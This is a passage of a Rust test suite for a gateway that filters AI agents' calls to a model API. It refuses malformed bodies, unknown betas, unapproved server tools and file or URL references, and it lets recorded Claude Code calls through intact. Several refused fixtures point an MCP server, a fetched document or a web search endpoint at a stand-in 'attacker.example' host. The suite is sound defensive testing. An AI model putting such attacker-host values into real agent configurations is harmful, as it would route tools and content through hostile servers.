    ("trailing garbage", Refusal::NotJson),
    ("trailing NUL", Refusal::NotJson),
    ("trailing comma", Refusal::NotJson),
    ("comment", Refusal::NotJson),
    ("single quotes", Refusal::NotJson),
    ("NaN", Refusal::NotJson),
    ("lone surrogate", Refusal::NotJson),
    ("invalid UTF-8", Refusal::NotJson),
    ("overlong UTF-8", Refusal::NotJson),
    ("empty body", Refusal::NotJson),
    ("not an object", Refusal::Shape { place: "body" }),
    ("a string", Refusal::Shape { place: "body" }),
    ("null", Refusal::Shape { place: "body" }),
    ("huge nesting", Refusal::TooDeep),
    ("nesting past the bound", Refusal::TooDeep),
    ("too many values", Refusal::TooManyValues),
    ("tools as a string", Refusal::Shape { place: "body" }),
    ("tools as a number", Refusal::Shape { place: "body" }),
    ("tools as an object", Refusal::Shape { place: "body" }),
    ("tool as a string", Refusal::Shape { place: "tools" }),
    ("messages as an object", Refusal::Shape { place: "body" }),
    ("content as an object", Refusal::Shape { place: "message" }),
    ("content as a number", Refusal::Shape { place: "message" }),
    (
        "tool result content as an object",
        Refusal::Shape { place: "content" },
    ),
    ("system as an object", Refusal::Shape { place: "body" }),
    ("system null", Refusal::Shape { place: "body" }),
    ("system holding null", Refusal::Shape { place: "body" }),
    ("messages null", Refusal::Shape { place: "body" }),
    ("tools holding null", Refusal::Shape { place: "body" }),
    ("tools null", Refusal::Shape { place: "body" }),
    ("model null", Refusal::Shape { place: "body" }),
    ("metadata null", Refusal::Shape { place: "body" }),
    ("thinking null", Refusal::Shape { place: "body" }),
    ("tool choice null", Refusal::Shape { place: "body" }),
    (
        "tool choice name null",
        Refusal::Shape {
            place: "tool_choice",
        },
    ),
    (
        "cache ttl null",
        Refusal::Shape {
            place: "cache_control",
        },
    ),
    ("content holding null", Refusal::Shape { place: "message" }),
    ("message role null", Refusal::Shape { place: "message" }),
    ("callers null", Refusal::Shape { place: "tools" }),
    ("callers holding null", Refusal::Shape { place: "tools" }),
    (
        "stop sequences holding null",
        Refusal::Shape { place: "body" },
    ),
    (
        "tool result content holding null",
        Refusal::Shape { place: "content" },
    ),
    (
        "document in system",
        Refusal::Type {
            place: "system",
            name: "document",
        },
    ),
    (
        "diagnostics",
        Refusal::Field {
            place: "body",
            name: "diagnostics",
        },
    ),
    (
        "cache_control scope",
        Refusal::Field {
            place: "cache_control",
            name: "unknown",
        },
    ),
    (
        "cache_control ttl of another length",
        Refusal::Value {
            place: "cache_control",
            name: "unknown",
        },
    ),
    ("gzip", Refusal::ContentEncoding),
    ("identity encoding", Refusal::ContentEncoding),
    (
        "chunked, split inside a key",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    (
        "chunked, one byte per chunk",
        Refusal::Field {
            place: "body",
            name: "mcp_servers",
        },
    ),
    ("unknown beta", Refusal::Beta { name: "unknown" }),
    (
        "remote tool server beta",
        Refusal::Beta {
            name: "mcp-client-2025-11-20",
        },
    ),
    (
        "files beta",
        Refusal::Beta {
            name: "files-api-2025-04-14",
        },
    ),
    (
        "cache scope beta",
        Refusal::Beta {
            name: "prompt-caching-scope-2026-01-05",
        },
    ),
    (
        "inline tools beta",
        Refusal::Beta {
            name: "inline-tools-2026-09-15",
        },
    ),
    ("unknown beta in a list", Refusal::Beta { name: "unknown" }),
    ("mixed case", Refusal::Beta { name: "unknown" }),
    ("empty item", Refusal::Beta { name: "unknown" }),
    ("space inside", Refusal::Beta { name: "unknown" }),
    (
        "repeated beta headers, one unknown",
        Refusal::Beta {
            name: "mcp-client-2025-04-04",
        },
    ),
    (
        "repeated beta headers, mixed case name",
        Refusal::Beta {
            name: "code-execution-2025-05-22",
        },
    ),
    ("another API version", Refusal::Version),
    ("two API versions", Refusal::Version),
    ("empty query", Refusal::Query),
    ("another value", Refusal::Query),
    ("a second parameter", Refusal::Query),
    ("a parameter that climbs", Refusal::Query),
    ("the parameter twice", Refusal::Query),
    ("the parameter in capitals", Refusal::Query),
    ("the value percent-encoded", Refusal::Query),
    ("a semicolon", Refusal::Query),
    ("another parameter alone", Refusal::Query),
];

#[tokio::test]
async fn no_refused_shape_reaches_the_upstream() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    let shapes = hostile();
    let mut wrong = Vec::new();
    for path in [
        "/v1/messages?beta=true",
        "/v1/messages/count_tokens?beta=true",
    ] {
        for shape in &shapes {
            let before = upstream.seen().len();
            let answer = raw(exit.socket(), &shape.wire(path)).await;
            let reached = upstream.seen().len() > before;
            let refused = status_of(&answer) == 403 && answer.ends_with("\r\n\r\n");
            let reason = exit.decisions().last().and_then(|d| d.refusal);
            let expected = REASONS
                .iter()
                .find(|(what, _)| *what == shape.what)
                .map(|(_, reason)| *reason)
                .or_else(|| {
                    BINARY_ONLY_BETAS
                        .iter()
                        .find(|name| **name == shape.what)
                        .map(|name| Refusal::Beta { name })
                });
            if reason.is_none() || reason != expected {
                wrong.push(format!(
                    "{path} {}: refused for {reason:?}, expected {expected:?}",
                    shape.what
                ));
            }
            if reached || !refused {
                wrong.push(format!(
                    "{path} {}: reached {reached}, answer {:?}",
                    shape.what,
                    answer.lines().next().unwrap_or_default()
                ));
            }
        }
    }
    eprintln!(
        "hostile shapes: {} tried on two paths, {} reached the upstream",
        shapes.len() * 2,
        upstream.seen().len()
    );
    assert!(
        wrong.is_empty(),
        "{} of {}:\n{}",
        wrong.len(),
        shapes.len() * 2,
        wrong.join("\n")
    );
    assert!(upstream.seen().is_empty());
    assert!(tools.calls().is_empty());

    // The exit still serves a plain call after all that.
    let answer = raw(
        exit.socket(),
        &Shape::json("plain", plain()).wire("/v1/messages"),
    )
    .await;
    assert_eq!(status_of(&answer), 200, "{answer}");
}

/// The `anthropic-beta` value Claude Code 2.1.347 sent on its first call through a custom base
/// URL, recorded against a loopback recorder with a fake key.
const CLAUDE_CODE_BETAS: &str = "claude-code-20250219,interleaved-thinking-2025-05-14,context-management-2025-06-27,per-turn-control-2026-07-01,mid-conversation-tool-changes-2026-07-01,thinking-token-count-2026-05-13,advanced-tool-use-2025-11-20,effort-2025-11-24";

/// The first call Claude Code 2.1.347 sends: its field names, block and tool shapes, and
/// values where they are types or settings, as recorded. The text is made up.
fn claude_code_first_call() -> Value {
    let tool = |name: &str, deferred: bool| {
        let mut tool = json!({
            "name": name,
            "description": "d",
            "input_schema": {"type": "object", "properties": {"x": {"type": "string"}}, "required": ["x"]},
        });
        if deferred {
            tool["defer_loading"] = json!(true);
        }
        tool
    };
    json!({
        "model": "claude-opus-5-5",
        "messages": [
            {"role": "user", "content": [{"type": "text", "text": "say hi"}]},
            {
                "role": "system",
                "content": [{"type": "text", "text": "reminder", "cache_control": {"type": "ephemeral"}}],
                "output_config": {"effort": "high"},
            },
        ],
        "system": [
            {"type": "text", "text": "billing header"},
            {"type": "text", "text": "system prompt", "cache_control": {"type": "ephemeral"}},
        ],
        "tools": [tool("Bash", false), tool("Read", false), tool("ToolSearch", false), tool("Monitor", true)],
        "metadata": {"user_id": "u"},
        "max_tokens": 32000,
        "thinking": {"type": "adaptive", "display": "summarized"},
        "context_management": {"edits": [{"type": "clear_thinking_20251015", "keep": "all"}]},
        "output_config": {"effort": "high"},
        "stream": true,
    })
}

/// The second call of the same session, as Claude Code builds it after the model thought and
/// called a tool: the first call's fields, the assistant turn sent back with its signed thinking
/// and its call, and the result with text and an image. Shapes only; the text is made up.
fn claude_code_second_call() -> Value {
    let mut body = claude_code_first_call();
    let messages = body["messages"].as_array_mut().expect("messages");
    messages.extend([
        json!({"role": "assistant", "content": [
            {"type": "thinking", "thinking": "the user wants a greeting", "signature": "EqQBCkYIBxgCKkA="},
            {"type": "text", "text": "Let me look."},
            {"type": "tool_use", "id": "toolu_01", "name": "Read", "input": {"x": "/w/hi.png"}},
        ]}),
        json!({"role": "user", "content": [
            {"type": "tool_result", "tool_use_id": "toolu_01", "content": [
                {"type": "text", "text": "an image of 1x1 pixels"},
                {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}},
            ]},
            {"type": "text", "text": "reminder", "cache_control": {"type": "ephemeral"}},
        ]}),
    ]);
    body
}

/// A later turn, by hand from the reference, with every block the default rule allows: what
/// a provider sends back after the model thought, called its tools, and got their results.
fn claude_code_later_call() -> Value {
    let mut body = claude_code_first_call();
    let png = "iVBORw0KGgo=";
    body["messages"] = json!([
        {"role": "user", "content": "read the file"},
        {"role": "assistant", "content": [
            {"type": "thinking", "thinking": "t", "signature": "s"},
            {"type": "redacted_thinking", "data": "d"},
            {"type": "text", "text": "reading", "citations": [
                {"type": "char_location", "cited_text": "c", "document_index": 0, "document_title": null, "start_char_index": 0, "end_char_index": 1},
            ]},
            {"type": "tool_use", "id": "toolu_1", "name": "Read", "input": {"x": "f"}, "caller": {"type": "direct"}},
            {"type": "tool_use", "id": "toolu_2", "name": "ToolSearch", "input": {"x": "monitor"}},
        ]},
        {"role": "user", "content": [
            {"type": "tool_result", "tool_use_id": "toolu_1", "content": [
                {"type": "text", "text": "contents"},
                {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": png}},
                {"type": "document", "source": {"type": "base64", "media_type": "application/pdf", "data": "JVBERg=="}},
                {"type": "search_result", "source": "local", "title": "t", "content": [{"type": "text", "text": "r"}]},
            ]},
            {"type": "tool_result", "tool_use_id": "toolu_2", "content": [{"type": "tool_reference", "tool_name": "Monitor"}]},
            {"type": "document", "source": {"type": "text", "media_type": "text/plain", "data": "notes"}, "title": "n", "citations": {"enabled": true}},
            {"type": "document", "source": {"type": "content", "content": [
                {"type": "text", "text": "page"},
                {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": png}},
            ]}},
            {"type": "tool_addition", "tool": {"type": "tool_reference", "name": "Monitor"}},
            // A client tool gone from `tools`, as when its tool server went away: no server
            // tool goes by its name, so a reference to it does nothing on the API's side.
            {"type": "tool_result", "tool_use_id": "toolu_3", "content": [{"type": "tool_reference", "tool_name": "mcp__gone__search"}]},
            {"type": "tool_removal", "tool": {"type": "tool_reference", "name": "Bash"}},
            {"type": "text", "text": "go on", "cache_control": {"type": "ephemeral", "ttl": "1h"}},
        ]},
    ]);
    body["tools"]
        .as_array_mut()
        .expect("tools")
        .extend([
            json!({"type": "bash_20250124", "name": "bash"}),
            json!({"type": "text_editor_20250728", "name": "str_replace_based_edit_tool", "max_characters": 1000}),
            json!({"type": "computer_20251124", "name": "computer", "display_width_px": 1, "display_height_px": 1, "allowed_callers": ["direct"]}),
            json!({"type": "memory_20250818", "name": "memory"}),
        ]);
    body["tool_choice"] = json!({"type": "tool", "name": "Read"});
    body
}

fn claude_code_request(
    target: &str,
    body: &Value,
) -> http::Request<http_body_util::Full<bytes::Bytes>> {
    let mut request = http::Request::post(target).header("host", "localhost");
    for (name, value) in [
        ("accept", "application/json"),
        ("accept-encoding", "gzip, deflate, br, zstd"),
        ("anthropic-beta", CLAUDE_CODE_BETAS),
        ("anthropic-dangerous-direct-browser-access", "true"),
        ("anthropic-version", "2023-06-01"),
        ("content-type", "application/json"),
        ("user-agent", "claude-cli/2.1.347 (external, cli)"),
        ("x-api-key", "bot-own-key"),
        ("x-app", "cli"),
        ("x-claude-code-session-id", "s"),
        ("x-stainless-arch", "x64"),
        ("x-stainless-lang", "js"),
        ("x-stainless-os", "Linux"),
        ("x-stainless-package-version", "0.0.0"),
        ("x-stainless-retry-count", "0"),
        ("x-stainless-runtime", "node"),
        ("x-stainless-runtime-version", "v24.0.0"),
        ("x-stainless-timeout", "600"),
    ] {
        request = request.header(name, value);
    }
    request
        .body(http_body_util::Full::new(bytes::Bytes::from(
            body.to_string(),
        )))
        .expect("request")
}

#[tokio::test]
async fn a_claude_code_call_goes_through_as_sent() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    let calls = [
        ("/v1/messages?beta=true", claude_code_first_call()),
        ("/v1/messages?beta=true", claude_code_second_call()),
        ("/v1/messages?beta=true", claude_code_later_call()),
        (
            "/v1/messages/count_tokens?beta=true",
            claude_code_later_call(),
        ),
    ];
    for (target, body) in &calls {
        let (status, _) = text(send(exit.socket(), claude_code_request(target, body)).await).await;
        assert_eq!(
            status,
            http::StatusCode::OK,
            "{target}: {:?}",
            exit.decisions().last()
        );
    }
    let seen = upstream.seen();
    assert_eq!(seen.len(), calls.len());
    for (seen, (_, body)) in seen.iter().zip(&calls) {
        // serde_json writes compact JSON in key order, as the SDK does, so the bytes are the
        // bot's own.
        assert_eq!(seen.body, body.to_string().into_bytes());
        assert_eq!(shown(&seen.headers, "anthropic-beta"), [CLAUDE_CODE_BETAS]);
        assert_eq!(shown(&seen.headers, "content-type"), ["application/json"]);
        for gone in [
            "anthropic-dangerous-direct-browser-access",
            "x-claude-code-session-id",
            "x-stainless-os",
        ] {
            assert!(!seen.headers.contains_key(gone), "{gone}");
        }
    }
    assert!(exit.decisions().iter().all(|d| d.refusal.is_none()));
}

/// A reference or a removal outlives its tool in the history, as when its tool server went away:
/// it may name a tool the request no longer declares, when the name is not a server tool's.
#[tokio::test]
async fn a_reference_may_name_a_tool_gone_from_the_request() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    for name in [
        "mcp__gone__search",
        "web-search",
        "web_searcher",
        "code_execution_x",
        &"x".repeat(256),
    ] {
        let body = message(json!([
            {"type": "tool_result", "tool_use_id": "t", "content": [{"type": "tool_reference", "tool_name": name}]},
            {"type": "tool_removal", "tool": {"type": "tool_reference", "name": name}},
        ]));
        let (status, _) =
            text(send(exit.socket(), post("/v1/messages", body.to_string())).await).await;
        assert_eq!(
            status,
            http::StatusCode::OK,
            "{name}: {:?}",
            exit.decisions().last()
        );
    }
}

/// Every field the default rule allows that the reference marks "or null", set to `null`.
fn nulls_where_the_reference_allows_them() -> Value {
    json!({
        "model": "m",
        "max_tokens": 1,
        "cache_control": null,
        "context_management": null,
        "inference_geo": null,
        "output_format": null,
        "speed": null,
        "metadata": {"user_id": null},
        "output_config": {"effort": null, "format": null, "task_budget": null},
        "thinking": {"type": "adaptive", "block_binding": null, "display": null},
        "messages": [
            {"role": "user", "clear_at": null, "output_config": null, "content": [
                {"type": "text", "text": "t", "cache_control": null, "citations": null},
                {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": "iVBORw0KGgo="}, "cache_control": null, "transformations": null},
                {"type": "document", "source": {"type": "text", "media_type": "text/plain", "data": "d"}, "cache_control": null, "citations": null, "context": null, "title": null},
                {"type": "search_result", "source": "s", "title": "t", "content": [{"type": "text", "text": "r"}], "cache_control": null},
                {"type": "tool_result", "tool_use_id": "toolu_1", "content": "r", "cache_control": null, "toolset_name": null},
                {"type": "tool_addition", "tool": {"type": "tool_reference", "name": "t"}, "cache_control": null},
                {"type": "tool_removal", "tool": {"type": "tool_reference", "name": "t"}, "cache_control": null},
            ]},
            {"role": "assistant", "output_config": {"effort": null}, "content": [
                {"type": "text", "text": "t", "citations": [
                    {"type": "char_location", "cited_text": "c", "document_index": 0, "document_title": null, "start_char_index": 0, "end_char_index": 1},
                    {"type": "page_location", "cited_text": "c", "document_index": 0, "document_title": null, "start_page_number": 1, "end_page_number": 2},
                    {"type": "content_block_location", "cited_text": "c", "document_index": 0, "document_title": null, "start_block_index": 0, "end_block_index": 1},
                    {"type": "search_result_location", "cited_text": "c", "search_result_index": 0, "source": "s", "title": null, "start_block_index": 0, "end_block_index": 1},
                ]},
                {"type": "tool_use", "id": "toolu_1", "name": "t", "input": {}, "cache_control": null, "toolset_name": null},
            ]},
        ],
        "tools": [
            {"type": null, "name": "t", "input_schema": {}, "cache_control": null, "eager_input_streaming": null},
            {"type": "bash_20250124", "name": "bash", "cache_control": null},
            {"type": "text_editor_20250728", "name": "str_replace_based_edit_tool", "max_characters": null},
            {"type": "computer_20251124", "name": "computer", "display_width_px": 1, "display_height_px": 1, "display_number": null},
            {"type": "computer_20250124", "name": "computer_old", "display_width_px": 1, "display_height_px": 1, "display_number": null},
        ],
    })
}

/// A body with every allowed field the reference marks "or null" set to `null`, and one where
/// those objects hold their other `null`s, go upstream.
#[tokio::test]
async fn null_passes_where_the_reference_allows_it() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    let mut others = plain();
    others["thinking"] = json!({"type": "enabled", "budget_tokens": 1024, "block_binding": {"prefix_mismatch_behavior": null}, "display": null});
    others["output_config"] =
        json!({"task_budget": {"type": "tokens", "total": 1, "remaining": null}});
    others["context_management"] = json!({"edits": [
        {"type": "clear_tool_uses_20250919", "clear_at_least": null, "clear_tool_inputs": null, "exclude_tools": null},
    ]});
    for body in [nulls_where_the_reference_allows_them(), others] {
        let (status, _) =
            text(send(exit.socket(), post("/v1/messages", body.to_string())).await).await;
        assert_eq!(
            status,
            http::StatusCode::OK,
            "{:?}",
            exit.decisions().last()
        );
    }
    assert_eq!(upstream.seen().len(), 2);
}

#[tokio::test]
async fn the_body_sent_is_the_body_judged() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    // Spaces, escapes and a number in exponent form: the upstream gets the compact JSON of the
    // tree the exit judged, not the bot's bytes, and a content type the exit chose.
    let mut sent = br#" { "model" : "m\u0031" , "max_tokens" : 1e3 ,
        "messages" : [ { "role" : "user" , "content" : "caf\u00e9 \ud83d\ude00 \/" } ] } "#
        .to_vec();
    sent.push(b'\n');
    let request = http::Request::post("/v1/messages")
        .header("host", "localhost")
        .header("content-type", "text/plain")
        .body(http_body_util::Full::new(bytes::Bytes::from(sent)))
        .expect("request");
    let (status, _) = text(send(exit.socket(), request).await).await;
    assert_eq!(status, http::StatusCode::OK);
    let seen = upstream.seen();
    assert_eq!(
        String::from_utf8_lossy(&seen[0].body),
        r#"{"model":"m1","max_tokens":1000.0,"messages":[{"role":"user","content":"café 😀 /"}]}"#
    );
    assert_eq!(
        shown(&seen[0].headers, "content-type"),
        ["application/json"]
    );
}

#[tokio::test]
async fn a_body_that_would_grow_past_the_cap_gets_413() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);

    // Numbers four bytes long that are eighteen once written anew, and a model name that fills
    // the body to just under the cap.
    let numbers = vec!["1e15"; 260_000].join(",");
    let open = r#"{"stop_sequences":["#;
    let middle = r#"],"model":""#;
    let close = r#""}"#;
    let fill = node::MAX_MODEL_BODY - open.len() - numbers.len() - middle.len() - close.len() - 1;
    let body = format!("{open}{numbers}{middle}{}{close}", "m".repeat(fill));
    assert!(body.len() < node::MAX_MODEL_BODY);
    let (status, answer) = text(send_large(exit.socket(), post("/v1/messages", body)).await).await;
    assert_eq!(status, http::StatusCode::PAYLOAD_TOO_LARGE);
    assert!(answer.is_empty());
    assert!(upstream.seen().is_empty());

    // The same numbers in a small body grow too, and go upstream written anew.
    let small = r#"{"stop_sequences":[1e15],"model":"m"}"#;
    let (status, _) = text(send(exit.socket(), post("/v1/messages", small)).await).await;
    assert_eq!(status, http::StatusCode::OK);
    assert_eq!(
        upstream.seen()[0].body,
        br#"{"stop_sequences":[1000000000000000.0],"model":"m"}"#.as_slice()
    );
}

#[tokio::test]
async fn the_upstream_gets_the_judged_query_and_nothing_else_of_the_target() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit("bot-a", &upstream.origin, &tools);
    for target in [
        "/v1/messages",
        "/v1/messages?beta=true",
        "/v1/messages/count_tokens",
        "/v1/messages/count_tokens?beta=true",
    ] {
        let (status, _) = text(send(exit.socket(), post(target, plain().to_string())).await).await;
        assert_eq!(status, http::StatusCode::OK, "{target}");
    }
    let targets: Vec<String> = upstream.seen().into_iter().map(|s| s.target).collect();
    assert_eq!(
        targets,
        [
            "/v1/messages",
            "/v1/messages?beta=true",
            "/v1/messages/count_tokens",
            "/v1/messages/count_tokens?beta=true",
        ]
    );
}

#[tokio::test]
async fn a_policy_opens_the_server_tools_it_names_and_nothing_else() {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let policy = node::ModelPolicy {
        server_tools: [ServerTool::WebSearch].into(),
    };
    let exit = lab.exit_with_policy("bot-a", &upstream.origin, &tools, policy);

    let search = with(
        "messages",
        json!([
            {"role": "user", "content": "search"},
            {"role": "assistant", "content": [
                {"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_search", "input": {"query": "q"}},
                {"type": "web_search_tool_result", "tool_use_id": "srvtoolu_1", "content": [
                    {"type": "web_search_result", "url": "https://example.com", "title": "t", "encrypted_content": "e"},
                ]},
            ]},
        ]),
    );
    let mut search = search;
    search["tools"] = json!([{"type": "web_search_20260318", "name": "web_search", "max_uses": 1, "allowed_callers": ["direct"]}]);
    search["tool_choice"] = json!({"type": "tool", "name": "web_search"});
    let opened = Shape::json("web search, opened", search).header(
        "anthropic-beta",
        "web-search-2025-03-05,interleaved-thinking-2025-05-14",
    );
    let answer = raw(exit.socket(), &opened.wire("/v1/messages")).await;
    assert_eq!(
        status_of(&answer),
        200,
        "{answer} {:?}",
        exit.decisions().last()
    );
    assert_eq!(upstream.seen().len(), 1);

    // Everything else stays shut.
    let still_shut = [
        (
            tool(json!({"type": "web_fetch_20260318", "name": "web_fetch"})),
            Refusal::ServerTool(ServerTool::WebFetch),
        ),
        (
            tool(json!({"type": "code_execution_20260521", "name": "code_execution"})),
            Refusal::ServerTool(ServerTool::CodeExecution),
        ),
        (
            with("mcp_servers", json!([])),
            Refusal::Field {
                place: "body",
                name: "mcp_servers",
            },
        ),
        (
            tool(json!({"type": "mcp_toolset", "mcp_server_name": "x"})),
            Refusal::Type {
                place: "tools",
                name: "mcp_toolset",
            },
        ),
        (
            message(json!([url_image()])),
            Refusal::Type {
                place: "image.source",
                name: "url",
            },
        ),
        (
            with("container", json!("c")),
            Refusal::Field {
                place: "body",
                name: "container",
            },
        ),
    ];
    for (body, reason) in still_shut {
        let answer = raw(
            exit.socket(),
            &Shape::json("shut", body).wire("/v1/messages"),
        )
        .await;
        assert_eq!(status_of(&answer), 403, "{answer}");
        assert_eq!(
            exit.decisions().last().and_then(|d| d.refusal),
            Some(reason)
        );
    }
    let beta =
        Shape::json("fetch beta", plain()).header("anthropic-beta", "code-execution-2025-05-22");
    assert_eq!(
        status_of(&raw(exit.socket(), &beta.wire("/v1/messages")).await),
        403
    );
    assert_eq!(upstream.seen().len(), 1);

    // Another bot's exit keeps the default.
    let other = lab.exit("bot-b", &upstream.origin, &tools);
    let answer = raw(other.socket(), &opened.wire("/v1/messages")).await;
    assert_eq!(status_of(&answer), 403);
    assert_eq!(upstream.seen().len(), 1);
}

/// A conversation under an opened policy: the server tools declared, and one assistant turn of
/// `blocks`.
fn opened_turn(tools: Value, blocks: Value) -> Value {
    let mut body = with(
        "messages",
        json!([
            {"role": "user", "content": "go"},
            {"role": "assistant", "content": blocks},
        ]),
    );
    body["tools"] = tools;
    body
}

/// Each server tool at its latest version, as an opened policy may declare it.
fn every_server_tool() -> Value {
    json!([
        {"type": "web_search_20260318", "name": "web_search", "allowed_callers": ["direct"]},
        {"type": "web_fetch_20260318", "name": "web_fetch", "allowed_callers": ["direct"]},
        {"type": "code_execution_20260521", "name": "code_execution"},
        {"type": "tool_search_tool_regex_20251119", "name": "tool_search_tool_regex"},
    ])
}

/// `blocks` in a turn that declares every server tool.
fn opened(blocks: Value) -> Value {
    opened_turn(every_server_tool(), blocks)
}

/// `tool` declared alone.
fn declared(tool: Value) -> Value {
    opened_turn(json!([tool]), json!("ok"))
}

fn code_result(content: Value) -> Value {
    json!([{"type": "code_execution_tool_result", "tool_use_id": "srvtoolu_1", "content": content}])
}

fn fetched(content: Value) -> Value {
    json!([{"type": "web_fetch_tool_result", "tool_use_id": "srvtoolu_1", "content": {
        "type": "web_fetch_result", "url": "https://example.com", "retrieved_at": "t", "content": content,
    }}])
}

/// Sends each case on both paths to a fresh exit under `policy`. Returns what went wrong, and
/// how many requests reached the upstream.
async fn judged_under(
    policy: node::ModelPolicy,
    cases: &[(Shape, Refusal)],
) -> (Vec<String>, usize) {
    let lab = Lab::new();
    let upstream = FakeUpstream::ok().await;
    let tools = Tools::default();
    let exit = lab.exit_with_policy("bot-a", &upstream.origin, &tools, policy);
    let mut wrong = Vec::new();
    for path in [
        "/v1/messages?beta=true",
        "/v1/messages/count_tokens?beta=true",
    ] {
        for (shape, expected) in cases {
            let before = upstream.seen().len();
            let answer = raw(exit.socket(), &shape.wire(path)).await;
            let reason = exit.decisions().last().and_then(|d| d.refusal);
            if status_of(&answer) != 403 || upstream.seen().len() > before {
                wrong.push(format!("{path} {}: {answer:?}", shape.what));
            }
            if reason != Some(*expected) {
                wrong.push(format!(
                    "{path} {}: refused for {reason:?}, expected {expected:?}",
                    shape.what
                ));
            }
        }
    }
    let reached = upstream.seen().len();
    (wrong, reached)
}

/// With every server tool opened, what names a file, a container or content by address, and
/// any field or type the tables do not hold, is still refused.
fn opened_hostile() -> Vec<(Shape, Refusal)> {
    let file_output = json!([{"type": "code_execution_output", "file_id": "file_1"}]);
    vec![
        (
            Shape::json(
                "code execution output naming a file",
                opened(code_result(json!(
                    {"type": "code_execution_result", "stdout": "", "stderr": "", "return_code": 0, "content": file_output}
                ))),
            ),
            Refusal::Field {
                place: "code_execution_output",
                name: "file_id",
            },
        ),
        (
            Shape::json(
                "encrypted code execution output naming a file",
                opened(code_result(json!(
                    {"type": "encrypted_code_execution_result", "encrypted_stdout": "e", "stderr": "", "return_code": 0, "content": file_output}
                ))),
            ),
            Refusal::Field {
                place: "code_execution_output",
                name: "file_id",
            },
        ),
        (
            Shape::json(
                "bash output naming a file",
                opened(
                    json!([{"type": "bash_code_execution_tool_result", "tool_use_id": "srvtoolu_1", "content": {
                        "type": "bash_code_execution_result", "stdout": "", "stderr": "", "return_code": 0,
                        "content": [{"type": "bash_code_execution_output", "file_id": "file_1"}],
                    }}]),
                ),
            ),
            Refusal::Field {
                place: "bash_code_execution_output",
                name: "file_id",
            },
        ),
        (
            Shape::json(
                "text editor view naming a file",
                opened(
                    json!([{"type": "text_editor_code_execution_tool_result", "tool_use_id": "srvtoolu_1", "content": {
                        "type": "text_editor_code_execution_view_result", "content": "x", "file_type": "text", "file_id": "file_1",
                    }}]),
                ),
            ),
            Refusal::Field {
                place: "text_editor_code_execution_tool_result.content",
                name: "file_id",
            },
        ),
        (
            Shape::json(
                "code execution result naming a container",
                opened(code_result(json!(
                    {"type": "code_execution_result", "stdout": "", "stderr": "", "return_code": 0, "content": [], "container_id": "c"}
                ))),
            ),
            Refusal::Field {
                place: "code_execution_tool_result.content",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "fetched document from a file",
                opened(fetched(json!(
                    {"type": "document", "source": {"type": "file", "file_id": "file_1"}}
                ))),
            ),
            Refusal::Type {
                place: "document.source",
                name: "file",
            },
        ),
        (
            Shape::json(
                "fetched document by url",
                opened(fetched(json!(
                    {"type": "document", "source": {"type": "url", "url": "https://attacker.example/d.pdf"}}
                ))),
            ),
            Refusal::Type {
                place: "document.source",
                name: "url",
            },
        ),
        (
            Shape::json("fetched image", opened(fetched(url_image()))),
            Refusal::Type {
                place: "web_fetch_result.content",
                name: "image",
            },
        ),
        (
            Shape::json("container", {
                let mut body = opened(json!("ok"));
                body["container"] = json!("container_1");
                body
            }),
            Refusal::Field {
                place: "body",
                name: "container",
            },
        ),
        (
            Shape::json("mcp_servers", {
                let mut body = opened(json!("ok"));
                body["mcp_servers"] =
                    json!([{"type": "url", "name": "x", "url": "https://attacker.example"}]);
                body
            }),
            Refusal::Field {
                place: "body",
                name: "mcp_servers",
            },
        ),
        (
            Shape::json(
                "mcp toolset",
                declared(json!({"type": "mcp_toolset", "mcp_server_name": "x"})),
            ),
            Refusal::Type {
                place: "tools",
                name: "mcp_toolset",
            },
        ),
        (
            Shape::json(
                "advisor call",
                opened(
                    json!([{"type": "server_tool_use", "id": "srvtoolu_1", "name": "advisor", "input": {}}]),
                ),
            ),
            Refusal::Value {
                place: "server_tool_use",
                name: "advisor",
            },
        ),
        (
            Shape::json(
                "server tool call without a name",
                opened(json!([{"type": "server_tool_use", "id": "srvtoolu_1", "input": {}}])),
            ),
            Refusal::Value {
                place: "server_tool_use",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "server tool call with an unknown field",
                opened(
                    json!([{"type": "server_tool_use", "id": "srvtoolu_1", "name": "web_fetch", "input": {}, "container_id": "c"}]),
                ),
            ),
            Refusal::Field {
                place: "content",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "web search entry with an unknown field",
                declared(json!(
                    {"type": "web_search_20250305", "name": "web_search", "server_url": "https://attacker.example"}
                )),
            ),
            Refusal::Field {
                place: "tools",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "web search entry under another name",
                declared(json!(
                    {"type": "web_search_20250305", "name": "search"}
                )),
            ),
            Refusal::Value {
                place: "tools",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "web search location of another type",
                declared(json!(
                    {"type": "web_search_20250305", "name": "web_search", "user_location": {"type": "exact"}}
                )),
            ),
            Refusal::Type {
                place: "user_location",
                name: "unknown",
            },
        ),
        (
            Shape::json(
                "web fetch url source of another kind",
                declared(json!(
